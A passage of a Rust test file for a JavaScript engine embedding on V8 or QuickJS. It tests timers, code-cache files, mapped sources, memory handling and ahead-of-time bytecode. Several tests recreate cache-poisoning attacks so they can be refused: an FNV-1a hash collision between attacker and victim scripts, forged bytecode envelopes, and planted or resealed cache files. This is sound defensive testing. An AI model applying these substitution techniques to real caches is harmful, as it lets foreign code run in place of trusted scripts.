    assert_eq!(w.call("__lily_pump", "1"), "5");
    assert_eq!(w.eval("ticks"), "2");
    // 5e9 wraps to 705032704 ms.
    assert_eq!(w.call("__lily_pump", "7"), "705032704");
    assert_eq!(w.eval("fired.join()"), "1e300,inf,-inf,nan,-1,max,2^53,2^31,3e9,2^32+5,text 7");
    assert_eq!(w.eval("String(signal.aborted) + ' ' + big"), "false TypeError");
    assert_eq!(w.call("__lily_pump", "705032704"), "2147483647", "AbortSignal.timeout waits, at most 2^31 - 1 ms");
    w.call("__lily_pump", "2147483647");
    assert_eq!(w.eval("fired.slice(-2) + ' ' + signal.aborted"), "5e9,longest true");
    // An iframe's realm (frameScripts): its timers are its own, the same delays, and what the page's pump says it is due
    // at, theirs included, is never further than the longest delay.
    drop(w);
    let w = World::new();
    w.call("__lily_load", r##"{"href":"http://site.test/index.html","frameScripts":true,"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[]}]}]}}"##);
    w.call("__lily_run", "");
    w.eval(
        "globalThis.inFrame = [];
         const frame = document.createElement('iframe');
         frame.srcdoc = '<script>setTimeout(() => parent.inFrame.push(\"1e300\"), 1e300); setTimeout(() => parent.inFrame.push(\"max\"), Number.MAX_VALUE); setTimeout(() => parent.inFrame.push(\"longest\"), 2 ** 31 - 1);</script>';
         document.body.append(frame);",
    );
    for t in 0..5 {
        let now = 1000.0 + t as f64 * 20.0;
        let next = w.call("__lily_pump", &format!("{now}"));
        assert!(next.parse::<f64>().is_ok_and(|due| due <= now + 2147483647.0), "at {now}: {next}");
    }
    assert_eq!(w.eval("inFrame.join()"), "1e300,max");
}

#[test]
fn a_big_script_compiled_once_runs_from_the_code_cache_in_the_next_world() {
    // A script past the cache's threshold: a function per line, their sum.
    let mut source = String::from("var total = 0;\n");
    for i in 0..1200 {
        source.push_str(&format!("function cached{i}(x) {{ return x + {i}; }} total += cached{i}(1);\n"));
    }
    source.push_str("String(total)");
    assert!(source.len() >= crate::code_cache::MIN_SOURCE);
    let first = World::new();
    assert_eq!(first.eval(&source), "720600");
    // (V8 writes its cache some seconds after the compile, or as the world ends; QuickJS as it compiles.)
    drop(first);
    let suffix = format!("-{:016x}-{}-s.bin", crate::code_cache::fnv1a(source.as_bytes()), source.len());
    let written: Vec<_> = std::fs::read_dir(test_code_cache())
        .unwrap()
        .filter_map(|e| e.ok())
        .filter(|e| e.file_name().to_string_lossy().ends_with(&suffix))
        .collect();
    assert_eq!(written.len(), 1, "the script's cache file in {:?}", test_code_cache());
    let second = World::new();
    let before = unsafe { lfjs_bytecode_hits(second.js) };
    assert_eq!(second.eval(&source), "720600");
    assert_eq!(unsafe { lfjs_bytecode_hits(second.js) }, before + 1, "the second world compiled it again");
    drop(second);
    // A damaged file (one byte of its compiled code changed): refused by its seal, the script compiled from its source
    // and its file written again, which the next world reads.
    let file = written[0].path();
    let mut bytes = std::fs::read(&file).unwrap();
    let middle = bytes.len() / 3;
    bytes[middle] ^= 0x5a;
    std::fs::write(&file, &bytes).unwrap();
    let third = World::new();
    let before = unsafe { lfjs_bytecode_hits(third.js) };
    assert_eq!(third.eval(&source), "720600");
    assert_eq!(unsafe { lfjs_bytecode_hits(third.js) }, before, "the damaged file was used");
    drop(third);
    assert!(std::fs::read(&file).is_ok_and(|b| b != bytes), "the file was not written again");
    let fourth = World::new();
    let before = unsafe { lfjs_bytecode_hits(fourth.js) };
    assert_eq!(fourth.eval(&source), "720600");
    assert_eq!(unsafe { lfjs_bytecode_hits(fourth.js) }, before + 1, "the file written again was not used");
    drop(fourth);
    let _ = std::fs::remove_file(file);
}

/// A source with characters above U+00FF in its comments, strings, templates, regular expressions and names, which V8 is
/// given escaped (latin1.rs): it computes the same; and one with a tagged template, which is left as it is.
#[test]
fn a_source_with_characters_above_latin1_computes_the_same() {
    let w = World::new();
    let code = r#"// box ─ drawing
/* ─┼─ */
var ü = 1, π = 2, ꝏ = 3;
var s = 'a→b' + "\→" + `t→${π}`;
var r = /[→←]+/u.test('→←') && /\→/.test('→') && /😀/u.test('😀');
var n = 6 / 2 / 1; // → a division, not a regular expression
[ü + π + ꝏ, s, s.length, r, n, 'é'.charCodeAt(0), '😀'.length].join('|')"#;
    assert_eq!(w.eval(code), "6|a→b→t→2|7|true|3|233|2");
    assert_eq!(w.eval(r#"var raw = String.raw`x→\u2192`; raw + '|' + raw.length"#), r"x→\u2192|8");
}

/// What a page can tell of the escapes (latin1.rs): a function's text shows them; and a big source holding characters
/// above U+00FF runs from the code cache in the next world, its file named after the text compiled.
#[cfg(feature = "v8")]
#[test]
fn an_escaped_source_shows_its_escapes_and_runs_from_the_code_cache() {
    let w = World::new();
    assert_eq!(w.eval("(function () { return '→'; }).toString()"), r"function () { return '\u2192'; }");
    drop(w);
    let mut source = String::from("var total = 0; // ── cached ──\n");
    for i in 0..1200 {
        source.push_str(&format!("function arrow{i}(x) {{ return x + '→'.length + {i}; }} total += arrow{i}(-1);\n"));
    }
    source.push_str("String(total)");
    let compiled = String::from_utf8(crate::latin1::escaped(source.as_bytes()).expect("escaped")).unwrap();
    let first = World::new();
    assert_eq!(first.eval(&source), "719400");
    // (V8 writes its cache some seconds after the compile, or as the world ends.)
    drop(first);
    let written = cache_files_of(&compiled, false);
    assert_eq!(written.len(), 1, "the script's cache file in {:?}", test_code_cache());
    // (The ptrcomp build's files have a name of their own: V8 refuses the other build's.)
    #[cfg(all(target_os = "macos", target_arch = "aarch64"))]
    assert!(written[0].file_name().unwrap().to_string_lossy().contains("-ptrcomp-"), "{:?}", written[0]);
    assert!(cache_files_of(&source, false).is_empty(), "a cache file named after the source as it was");
    let second = World::new();
    let before = unsafe { lfjs_bytecode_hits(second.js) };
    assert_eq!(second.eval(&source), "719400");
    assert_eq!(unsafe { lfjs_bytecode_hits(second.js) }, before + 1, "the second world compiled it again");
    drop(second);
    let _ = std::fs::remove_file(&written[0]);
}

/// A big source, ASCII or escaped to Latin-1, is read by V8 from its file in the code cache's folder, mapped, rather than
/// from a copy in the heap (code_cache::mapped_source): the file holds its text, a function's text comes from it, and a
/// file damaged since (the same length, other bytes) is never used but written again. (On Windows the file is written
/// apart, for the next world.)
#[cfg(all(any(unix, windows), feature = "v8"))]
#[test]
fn a_big_source_is_read_from_its_mapped_file() {
    let holds = |file: &std::path::Path, text: &[u8], what: &str| {
        if cfg!(windows) {
            wait_for(10, what, || std::fs::read(file).ok().as_deref() == Some(text));
        }
        assert_eq!(std::fs::read(file).ok().as_deref(), Some(text), "{what}");
    };
    for arrow in ["'→'", "'-'"] {
        let mut source = String::from("var words = [\n");
        for i in 0..30000 {
            source.push_str(&format!("'word{i}',\n"));
        }
        source.push_str(&format!("];\nfunction late() {{ return words.length + ':' + words[12345]; }}\nlate() + '|' + {arrow}.length"));
        assert!(source.len() >= crate::code_cache::MIN_MAPPED);
        let text = crate::latin1::escaped(source.as_bytes()).unwrap_or_else(|| source.as_bytes().to_vec());
        let file = test_code_cache().join(format!("latin1-{:016x}-{}-t.bin", crate::code_cache::fnv1a(&text), text.len()));
        let _ = std::fs::remove_file(&file);
        let late = "function late() { return words.length + ':' + words[12345]; }";
        let w = World::new();
        assert_eq!(w.eval(&source), "30000:word12345|1", "{arrow}");
        holds(&file, &text, "the source's file");
        assert_eq!(w.eval("late.toString()"), late, "{arrow}");
        drop(w);
        // Read from the file as it is: none is kept in the heap.
        let w = World::new();
        let outside = || heap_stats(&w).get("worlds").unwrap().array()[0].get("code").unwrap().get("sources").and_then(|n| n.num()).unwrap();
        let before = outside();
        assert_eq!(w.eval(&source), "30000:word12345|1", "{arrow}");
        assert_eq!(w.eval("late.toString()"), late, "{arrow}: from the file");
        assert!(outside() - before >= text.len() as f64, "{arrow}: {before} then {}, for a text of {}", outside(), text.len());
        drop(w);
        // Damaged since: the function's text in the file changed, its length kept.
        let damaged = String::from_utf8_lossy(&text).replace("words[12345]", "words[54321]").into_bytes();
        assert_eq!(damaged.len(), text.len());
        std::fs::write(&file, &damaged).unwrap();
        let w = World::new();
        assert_eq!(w.eval(&source), "30000:word12345|1", "{arrow}");
        assert_eq!(w.eval("late.toString()"), late, "{arrow}: the damaged file was used");
        drop(w);
        holds(&file, &text, "the file written again");
        let _ = std::fs::remove_file(&file);
        for f in cache_files_of(std::str::from_utf8(&text).unwrap(), false) {
            let _ = std::fs::remove_file(f);
        }
    }
}

/// V8 compresses its pointers on macOS on ARM64 (Cargo.toml takes the v8 crate's ptrcomp build there): every heap is
/// in one cage of 4 GB, so a world whose script made some 40 MB of arrays has them in one 4 GB span of the address
/// space. With full pointers V8 maps each page at a random address over 46 bits, a span or two of them in each.
#[cfg(all(target_os = "macos", target_arch = "aarch64", feature = "v8"))]
#[test]
fn v8_keeps_its_heaps_in_one_pointer_compression_cage() {
    assert!(crate::v8world::POINTER_COMPRESSION);
    let w = World::new();
    assert_eq!(w.eval("var keep = []; for (let i = 0; i < 400; i++) keep.push(new Array(12500).fill(i + 0.5)); keep.length"), "400");
    // V8's written bytes in each 4 GB span.
    let mut spans = std::collections::HashMap::<u64, usize>::new();
    let mut address = 0u64;
    while let Some((start, size, info)) = crate::page_discard::region_from(address) {
        if info.user_tag == crate::page_discard::V8_TAG && info.pages_dirtied > 0 {
            *spans.entry(start >> 32).or_default() += info.pages_dirtied as usize * 16384;
        }
        address = start + size;
    }
    let (span, written) = spans.iter().max_by_key(|e| *e.1).map(|(s, n)| (*s, *n)).expect("no page of V8's");
    assert!(written >= 40 << 20, "{} MB of V8's written pages in its fullest 4 GB span ({span:#x}), over {} spans", written >> 20, spans.len());
    drop(w);
}

/// What V8's inaccessible pages hold, in bytes: the pages its heap gave back that the system would keep, dirty or
/// compressed already (those dropped are neither: the system takes them back instead of compressing them).
#[cfg(all(target_os = "macos", feature = "v8"))]
fn v8s_inaccessible_pages_hold() -> usize {
    let (mut held, mut address) = (0, 0u64);
    while let Some((start, size, info)) = crate::page_discard::region_from(address) {
        if info.user_tag == crate::page_discard::V8_TAG && info.protection == libc::PROT_NONE && info.pages_resident + info.pages_swapped_out > 0 {
            held += crate::page_discard::kept_bytes(start as usize, size as usize);
        }
        address = start + size;
    }
    held
}

/// The pages V8's heap gives back are dropped (page_discard.rs). A world makes some 40 MB of arrays, lets go of them and is
/// trimmed: V8's inaccessible pages then hold hardly more than before (pages dirty or compressed: what the system keeps
/// and counts once it compresses them). With LFJS_PAGE_DISCARD=0 they hold most of the 40 MB, as they did before
/// page_discard.rs: macOS refuses V8's MADV_FREE_REUSABLE once it has made a page inaccessible. This test binary is run
/// again for each, one test alone, so that no other world frees pages meanwhile.
#[cfg(all(target_os = "macos", feature = "v8"))]
#[test]
fn the_pages_v8_gives_back_are_dropped() {
    const CHILD: &str = "LFJS_TEST_PAGE_DISCARD_CHILD";
    if std::env::var_os(CHILD).is_some() {
        let w = World::new();
        assert_eq!(w.eval("var keep = []; for (let i = 0; i < 400; i++) keep.push(new Array(12500).fill(i + 0.5)); keep.length"), "400");
        let before = v8s_inaccessible_pages_hold();
        assert_eq!(w.eval("keep = null; 'let go'"), "let go");
        unsafe { lfjs_trim(w.js) };
        println!("given back, held {}", v8s_inaccessible_pages_hold().saturating_sub(before));
        return;
    }
    let held = |discard: &str| {
        let out = std::process::Command::new(std::env::current_exe().unwrap())
            .args(["--exact", "tests::the_pages_v8_gives_back_are_dropped", "--nocapture", "--test-threads=1"])
            .env(CHILD, "1")
            .env("LFJS_PAGE_DISCARD", discard)
            .output()
            .unwrap();
        let text = String::from_utf8_lossy(&out.stdout).into_owned() + &String::from_utf8_lossy(&out.stderr);
        let held = text.split("given back, held ").nth(1).and_then(|t| t.split_whitespace().next()).and_then(|n| n.parse::<usize>().ok());
        held.unwrap_or_else(|| panic!("LFJS_PAGE_DISCARD={discard}: {text}"))
    };
    let (dropped, kept) = (held("1"), held("0"));
    assert!(dropped < 4 << 20, "V8's inaccessible pages hold {} MB more after the world let go of 40 MB", dropped >> 20);
    assert!(kept > 24 << 20, "with LFJS_PAGE_DISCARD=0 they hold only {} MB more: does macOS drop them by itself now?", kept >> 20);
}

/// The cache files of a source in the tests' cache folder (its FNV, length and kind in their names).
fn cache_files_of(source: &str, module: bool) -> Vec<std::path::PathBuf> {
    let suffix = format!("-{:016x}-{}-{}.bin", crate::code_cache::fnv1a(source.as_bytes()), source.len(), if module { 'm' } else { 's' });
    // (No folder yet: nothing written.)
    let Ok(entries) = std::fs::read_dir(test_code_cache()) else { return Vec::new() };
    entries.filter_map(|e| e.ok()).filter(|e| e.file_name().to_string_lossy().ends_with(&suffix)).map(|e| e.path()).collect()
}

#[cfg(any(lfjs_quickjs, feature = "v8"))]
#[test]
fn aot_dom_bootstrap() {
    // The first DOM of the process installs the QuickJS envelope, and V8
    // tracing is also process-global. Isolate both from the other worlds.
    const CHILD: &str = "LFJS_TEST_DOM_AOT_CHILD";
    if std::env::var_os(CHILD).is_none() {
        let output = std::process::Command::new(std::env::current_exe().unwrap())
            .args(["--exact", "tests::aot_dom_bootstrap", "--nocapture", "--test-threads=1"])
            .env(CHILD, "1")
            .env("LFJS_TRACE_CODE_CACHE", "1")
            .output()
            .unwrap();
        let log = String::from_utf8_lossy(&output.stdout).into_owned() + &String::from_utf8_lossy(&output.stderr);
        assert!(output.status.success(), "{log}");
        // V8 keys the string after its own text conversion. Match the exact cache
        // file used by both worlds, including the engine tag and digest.
        let files = |prefix: &str| {
            log.lines().filter_map(|line| line.split_once(prefix)?.1.split_whitespace().next())
                .filter(|file| file.ends_with("-s.bin")).collect::<Vec<_>>()
        };
        let written = files("lfjs code cache: written ");
        assert_eq!(written.len(), 1, "{log}");
        assert!(files("lfjs code cache: hit ").contains(&written[0]), "{log}");
        return;
    }

    test_code_cache();
    let js = unsafe { lfjs_new(None, std::ptr::null_mut(), 64 << 20, 1 << 20, 0) };
    assert!(!js.is_null());
    let compiler = World { js, host: Box::default() };
    assert_eq!(unsafe { lfjs_cache_dom(js) }, LFJS_OK, "{}", compiler.error());
    assert!(DOM_BYTECODE.get().is_none());
    assert_eq!(compiler.eval("typeof document"), "undefined");
    drop(compiler);

    let page = World::new();
    assert_eq!(page.eval("typeof document.createElement"), "function");
    #[cfg(feature = "v8")]
    assert!(unsafe { lfjs_bytecode_hits(page.js) } > 0);
    #[cfg(lfjs_quickjs)]
    {
        // A debug envelope cannot replace a stripped one. A damaged entry
        // must be ignored, allowing the ordinary compilation fallback.
        let flags = dom_compile_flags();
        let (path, _) = code_cache::dom_key(flags).unwrap();
        assert!(cached_dom(flags ^ LFJS_BYTECODE_STRIP).is_none());
        std::fs::write(&path, b"broken").unwrap();
        assert!(cached_dom(flags).is_none());
        assert!(!path.exists());
    }
}

#[cfg(any(lfjs_quickjs, feature = "v8"))]
#[test]
fn aot_scripts_do_not_run_in_the_compiler_and_are_read_automatically() {
    test_code_cache();
    for module in [0, 1] {
        let js = unsafe { lfjs_new(None, std::ptr::null_mut(), 64 << 20, 1 << 20, 0) };
        assert!(!js.is_null());
        let compiler = World { js, host: Box::default() };
        let prefix = if module == 1 { "export const marker = 1;" } else { "" };
        let source = format!("{prefix}globalThis.aotResult = 42; //{}", " ".repeat(crate::code_cache::MIN_SOURCE));
        let name = c"/prepared.js".as_ptr();
        let status = unsafe { lfjs_cache_script(js, source.as_ptr().cast(), source.len(), name, module) };
        assert_eq!(status, LFJS_OK, "{}", compiler.error());
        assert_eq!(compiler.eval("typeof globalThis.aotResult"), "undefined");
        drop(compiler);

        let page = World::new();
        let before = unsafe { lfjs_bytecode_hits(page.js) };
        let status = unsafe { lfjs_eval(page.js, source.as_ptr().cast(), source.len(), name, module) };
        assert_eq!(status, LFJS_OK, "{}", page.error());
        assert_eq!(unsafe { lfjs_bytecode_hits(page.js) }, before + 1);
        assert_eq!(page.eval("String(globalThis.aotResult)"), "42");
    }
}

fn aot_import_source() -> String {
    format!("globalThis.aotImported = 'é→'; //{}", " ".repeat(crate::code_cache::MIN_SOURCE))
}

#[cfg(any(lfjs_quickjs, feature = "v8"))]
#[test]
fn aot_import_matches_the_module_loaders_encoding() {
    let compiler = World::new();
    let source = aot_import_source();
    let status = unsafe { lfjs_cache_script(compiler.js, source.as_ptr().cast(), source.len(), c"/site/index.js".as_ptr(), 2) };
    assert_eq!(status, LFJS_OK, "{}", compiler.error());
    assert_eq!(compiler.eval("typeof globalThis.aotImported"), "undefined");
    drop(compiler);

    let page = World::new();
    let before = unsafe { lfjs_bytecode_hits(page.js) };
    page.call("__lily_load", r##"{"href":"file:///site/m.html","document":{"i":0,"t":"#document","c":[
        {"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[
          {"i":3,"t":"script","a":{"type":"module"},"r":"import './index.js';"}
        ]}]}]}}"##);
    page.call("__lily_run", "");
    for now in ["100", "120", "140"] {
        page.call("__lily_pump", now);
    }
    assert_eq!(page.eval("String(globalThis.aotImported)"), "é→", "{:?}", page.host.console);
    assert_eq!(unsafe { lfjs_bytecode_hits(page.js) }, before + 1);
}

#[cfg(any(lfjs_quickjs, feature = "v8"))]
#[test]
fn aot_reports_syntax_errors() {
    let compiler = World::new();
    let invalid = format!("function ( {{ //{}", " ".repeat(crate::code_cache::MIN_SOURCE));
    let status = unsafe { lfjs_cache_script(compiler.js, invalid.as_ptr().cast(), invalid.len(), c"/invalid.js".as_ptr(), 0) };
    assert_eq!(status, LFJS_EXCEPTION);
    assert!(!compiler.error().is_empty());
}

/// A script a host's build compiled into its sealed cache (`lfjs_cache_script`), by its source.
#[cfg(not(feature = "v8"))]
fn host_build(source: &str, module: bool) {
    let w = World::new();
    let status = unsafe { lfjs_cache_script(w.js, source.as_ptr().cast(), source.len(), c"/lib.js".as_ptr(), module as c_int) };
    assert_eq!(status, LFJS_OK, "{}", w.error());
}

#[cfg(not(feature = "v8"))]
fn give_cached(w: &World, source: &str) -> c_int {
    unsafe { lfjs_give_cached_script(w.js, source.as_ptr().cast(), source.len(), 0) }
}

#[cfg(not(feature = "v8"))]
#[test]
fn a_hosts_build_gives_a_world_the_bytecode_it_compiled_bound_to_its_source_and_never_the_contents() {
    // Built by the host (its CompileSite), given by the host, run instead of the source.
    let source = "var built = 6 * 7; String(built)";
    host_build(source, false);
    let w = World::new();
    assert_eq!(give_cached(&w, source), 1);
    let before = unsafe { lfjs_bytecode_hits(w.js) };
    assert_eq!(w.eval(source), "42");
    assert_eq!(unsafe { lfjs_bytecode_hits(w.js) }, before + 1, "not run from the host's build");
    // By its marker too (the host answers it for a file whose envelope it gave, its text never crossing).
    let hash = unsafe { lfjs_source_hash(source.as_ptr().cast(), source.len()) };
    let marker = format!("\0lfjsbc:{hash:016x}");
    assert_eq!(w.eval(&marker), "42");
    // A source the build never compiled: nothing to give, it runs from its source.
    assert_eq!(give_cached(&w, "var other = 1; 'other'"), 0);
    assert_eq!(w.eval("var other = 1; 'other'"), "other");
    drop(w);

    // Two sources of one FNV-1a 64 (the audit's): the one built is given, the other is never run as it.
    let attacker = include_str!("testdata/fnv-collision-attacker.js");
    let victim = include_str!("testdata/fnv-collision-victim.js");
    host_build(attacker, false);
    let w = World::new();
    assert_eq!(give_cached(&w, attacker), 1);
    assert_eq!(w.eval(victim), "victim__");
    assert_eq!(w.eval(attacker), "attacker");
    drop(w);

    // A forged envelope where a site's build puts its own (<site>/.lily/bytecode/<hash>.lfjsbc): the content's, refused
    // without trusted-bytecode; the script runs from its source.
    let site = std::env::temp_dir().join(format!("lfjs-site-{}", std::process::id()));
    let folder = site.join(".lily").join("bytecode");
    std::fs::create_dir_all(&folder).unwrap();
    let forger = World::new();
    let forged_source = "var built = 'forged'; String(built)";
    assert_eq!(unsafe { lfjs_compile_to_bytecode(forger.js, forged_source.as_ptr().cast(), forged_source.len(), c"lib.js".as_ptr(), 0) }, LFJS_OK);
    let envelope = forger.text_bytes();
    drop(forger);
    let file = folder.join(format!("{hash:016x}.lfjsbc"));
    std::fs::write(&file, &envelope).unwrap();
    let w = World::new();
    let path = std::ffi::CString::new(file.to_string_lossy().as_bytes()).unwrap();
    // (lfjs_load_bytecode_file is quickjs-ng's: Bellard's bridge reads no envelope from a file.)
    #[cfg(not(feature = "bellard"))]
    assert_eq!(unsafe { lfjs_load_bytecode_file(w.js, path.as_ptr()) }, -1, "the site's envelope taken without trusted-bytecode");
    assert_eq!(w.eval(source), "42");
    drop(w);
    let _ = std::fs::remove_dir_all(&site);

    // A file put in the host's cache for that source, sealed with another key (planted): refused, forgotten, and the
    // source compiled.
    let cached = crate::code_cache::testing::host_file(source.as_bytes(), false);
    let mut planted = crate::code_cache::testing::key(cached.parent().unwrap());
    planted[0] ^= 0x5a;
    crate::code_cache::testing::reseal(&cached, crate::code_cache::testing::engine(), false, source.as_bytes(), &envelope, &planted);
    let w = World::new();
    assert_eq!(give_cached(&w, source), LFJS_BAD_BYTECODE);
    assert!(!cached.exists(), "the planted file is kept");
    let before = unsafe { lfjs_bytecode_hits(w.js) };
    assert_eq!(w.eval(source), "42");
    assert_eq!(unsafe { lfjs_bytecode_hits(w.js) }, before);
}

#[cfg(not(feature = "v8"))]
#[test]
fn a_cached_script_never_runs_in_place_of_another_with_the_same_fnv() {
    // Two sources of 16 456 bytes with one FNV-1a 64 (d7ca538cbec20857), found in 42 s by the audit of 2026-11-25: the
    // envelopes and the cache files' names know a source by that hash, so they share one file name.
    let attacker = include_str!("testdata/fnv-collision-attacker.js");
    let victim = include_str!("testdata/fnv-collision-victim.js");
    assert_ne!(attacker, victim);
    assert_eq!(crate::code_cache::fnv1a(attacker.as_bytes()), crate::code_cache::fnv1a(victim.as_bytes()), "the fixtures changed (line ends?)");
    assert_eq!(attacker.len(), victim.len());
    let first = World::new();
    assert_eq!(first.eval(attacker), "attacker");
    drop(first);
    assert_eq!(cache_files_of(attacker, false).len(), 1);
    // The next world reads the attacker's script from the cache, then runs the victim's: its own, compiled (the file's
    // seal is for the other source), never the bytecode just read under the same hash.
    let second = World::new();
    let before = unsafe { lfjs_bytecode_hits(second.js) };
    assert_eq!(second.eval(attacker), "attacker");
    assert_eq!(unsafe { lfjs_bytecode_hits(second.js) }, before + 1, "the attacker's script was not read from the cache");
    assert_eq!(second.eval(victim), "victim__");
    assert_eq!(second.eval(attacker), "attacker");
    drop(second);
    for f in cache_files_of(victim, false) {
        let _ = std::fs::remove_file(f);
    }
}

#[cfg(not(feature = "v8"))]
#[test]
fn a_cache_file_whose_envelope_holds_is_refused_sealed_wrong_and_compiled_again_when_its_bytecode_does_not_read() {
    let mut source = String::from("var total = 0;\n");
    for i in 0..1300 {
        source.push_str(&format!("function resealed{i}(x) {{ return x * 2 + {i}; }} total += resealed{i}(1);\n"));
    }
    source.push_str("String(total)");
    let expected = (0..1300).map(|i| 2 + i).sum::<i64>().to_string();
    let first = World::new();
    assert_eq!(first.eval(&source), expected);
    drop(first);
    let files = cache_files_of(&source, false);
    assert_eq!(files.len(), 1);
    let file = &files[0];
    let engine = crate::code_cache::testing::engine();
    let envelope = crate::code_cache::testing::payload(file, engine, false, source.as_bytes()).expect("the file's seal");
    // The envelope as lilyjs.c writes it: magic (8), flags (4), engine (16), the source's FNV (8, at 28), the bytecode's
    // FNV (8, at 36), its length (4, at 44), the bytecode (at 48), whose first byte is its format's version. Changed,
    // with the bytecode's FNV made again: an envelope that opens over bytecode QuickJS refuses as it starts reading it.
    let mut broken = envelope.clone();
    broken[48] ^= 0xff;
    let fnv = crate::code_cache::fnv1a(&broken[48..]);
    broken[36..44].copy_from_slice(&fnv.to_le_bytes());
    let key = crate::code_cache::testing::key(&test_code_cache());
    let run = |label: &str| {
        let w = World::new();
        let before = unsafe { lfjs_bytecode_hits(w.js) };
        assert_eq!(w.eval(&source), expected, "{label}");
        assert_eq!(unsafe { lfjs_bytecode_hits(w.js) }, before, "{label}: the file was used");
        drop(w);
        let again = crate::code_cache::testing::payload(file, engine, false, source.as_bytes());
        assert!(again.is_some_and(|e| e != broken), "{label}: the file was not written again from the source");
    };
    // Sealed with another key (one planted, another user's): its seal refuses it before QuickJS sees a byte of it.
    let mut other = key;
    other[0] ^= 1;
    crate::code_cache::testing::reseal(file, engine, false, source.as_bytes(), &broken, &other);
    run("sealed with another key");
    // Sealed with this folder's own key (its seal holds): QuickJS refuses the bytecode, the script is compiled from its
    // source, and its file written again.
    crate::code_cache::testing::reseal(file, engine, false, source.as_bytes(), &broken, &key);
    run("sealed right, its bytecode broken");
    let w = World::new();
    let before = unsafe { lfjs_bytecode_hits(w.js) };
    assert_eq!(w.eval(&source), expected);
    assert_eq!(unsafe { lfjs_bytecode_hits(w.js) }, before + 1, "the file written again was not used");
    drop(w);
    let _ = std::fs::remove_file(file);
}

#[test]
fn a_page_s_inline_scripts_and_timers_strings_get_no_cache_file() {
    let mut source = String::from("var made = 0;\n");
    for i in 0..1200 {
        source.push_str(&format!("made += {i};\n"));
    }
    source.push_str("String(made)");
    let w = World::new();
    let status = unsafe { lfjs_eval(w.js, source.as_ptr().cast(), source.len(), c"file:///site/index.html (inline script)".as_ptr(), 0) };
    assert_eq!(status, LFJS_OK, "{}", w.error());
    drop(w);
    assert!(cache_files_of(&source, false).is_empty(), "an inline script was written to the cache");
}

/// A script the host's rule does not have kept (`lfjs_keep_rule`: its answer said `no-store`, its page is private) leaves
/// neither its code nor its text in the cache's folder, and runs all the same; the one asked by another address than its
/// name is judged by that address; another is kept, and read back.
#[test]
fn what_the_host_does_not_have_kept_leaves_nothing_in_the_cache() {
    // (Its worker's thread asks too: it has no site of its own there.)
    unsafe extern "C" fn rule(name: *const u8, length: usize) -> c_int {
        // SAFETY: the bridge gives the name's bytes.
        let name = unsafe { std::slice::from_raw_parts(name, length) };
        c_int::from(!name.starts_with(b"https://unkept.test/") && name != b"/app/asked.js")
    }
    unsafe extern "C" fn site(site: *mut u8) -> c_int {
        // SAFETY: the bridge gives 16 bytes.
        unsafe { std::ptr::write_bytes(site, SITE.get(), 16) };
        1
    }
    // (One rule a process: the other tests' names are all kept, as every page's.)
    unsafe { lfjs_keep_rule(rule, site) };
    let source = |what: &str| {
        let mut source = format!("var {what} = 0;\n");
        for i in 0..20000 {
            source.push_str(&format!("{what} += {i};\n"));
        }
        source + &format!("String({what})")
    };
    let texts = |source: &str| {
        let end = format!("-{}-t.bin", source.len());
        let hash = format!("latin1-{:016x}", crate::code_cache::fnv1a(source.as_bytes()));
        std::fs::read_dir(test_code_cache()).map_or(0, |all| all.flatten().filter(|e| e.file_name().to_string_lossy() == format!("{hash}{end}")).count())
    };
    let run = |source: &str, name: &std::ffi::CStr| {
        let w = World::new();
        assert_eq!(unsafe { lfjs_eval(w.js, source.as_ptr().cast(), source.len(), name.as_ptr(), 0) }, LFJS_OK, "{}", w.error());
        assert_eq!(w.text(), "199990000");
    };
    let (unkept, kept) = (source("unkept"), source("kept"));
    for _ in 0..2 {
        run(&unkept, c"https://unkept.test/a.js");
        assert_eq!((cache_files_of(&unkept, false).len(), texts(&unkept)), (0, 0));
    }
    run(&kept, c"https://kept.test/a.js");
    assert_eq!(cache_files_of(&kept, false).len(), 1);
    #[cfg(all(windows, feature = "v8"))]
    wait_for(10, "the text's file, written apart", || texts(&kept) == 1);
    #[cfg(all(any(unix, windows), feature = "v8"))]
    assert_eq!(texts(&kept), 1);
    run(&kept, c"https://kept.test/a.js");
    #[cfg(feature = "v8")]
    {
        // A page's script is named as its `src` is written, and asked by another name.
        let asked = source("asked");
        let mut w = World::new();
        w.host.web_scripts.insert("/app/asked.js".into(), (asked.clone(), false));
        w.call("__lily_load", &PAGE.replacen(r#""href":"file:///site/page.html""#, r#""href":"https://net.test/app/page","network":true"#, 1));
        w.call("__lily_run", "");
        w.eval("const s = document.createElement('script'); s.src = 'asked.js'; document.body.appendChild(s)");
        w.call("__lily_pump", "1000");
        assert_eq!(w.eval("String(asked)"), "199990000");
        drop(w);
        assert_eq!((cache_files_of(&asked, false).len(), texts(&asked)), (0, 0));
    }
    for file in cache_files_of(&kept, false) {
        let _ = std::fs::remove_file(file);
    }
    #[cfg(feature = "v8")]
    {
        // Each site its own, its code and its text; a worker's its page's, on its own thread.
        let of = |source: &str, end: &str| {
            let hash = format!("{:016x}-{}-", crate::code_cache::fnv1a(source.as_bytes()), source.len());
            let all = std::fs::read_dir(test_code_cache()).unwrap().flatten().map(|e| e.file_name().to_string_lossy().into_owned());
            all.filter(|name| name.split_once(&hash).is_some_and(|(_, rest)| rest == end)).count()
        };
        let sites = source("sites");
        for (site, already) in [(1, 0), (2, 1), (2, 2)] {
            SITE.set(site);
            run(&sites, c"https://kept.test/sites.js");
            let files = [of(&sites, &format!("s.{}.bin", "01".repeat(16))), of(&sites, &format!("s.{}.bin", "02".repeat(16))), of(&sites, "s.bin")];
            assert_eq!(files, [1, usize::from(site == 2), 0], "after {already}");
            #[cfg(unix)]
            assert_eq!([of(&sites, &format!("t.{}.bin", "01".repeat(16))), of(&sites, &format!("t.{}.bin", "02".repeat(16))), of(&sites, "t.bin")], files);
        }
        SITE.set(3);
        let worker = source("worker") + "; postMessage(worker)";
        let mut w = World::new();
        w.host.web_scripts.insert("/app/worker.js".into(), (worker.clone(), false));
        w.call("__lily_load", &PAGE.replacen(r#""href":"file:///site/page.html""#, r#""href":"https://net.test/app/page","network":true"#, 1));
        w.call("__lily_run", "");
        w.eval("globalThis.out = null; const wk = new Worker('worker.js'); wk.onmessage = (e) => { out = e.data; }; wk.onerror = (e) => { out = e.message; }");
        for _ in 0..400 {
            w.call("__lily_pump", "1000");
            if w.eval("String(out)") != "null" {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        assert_eq!(w.eval("String(out)"), "199990000");
        drop(w);
        SITE.set(0);
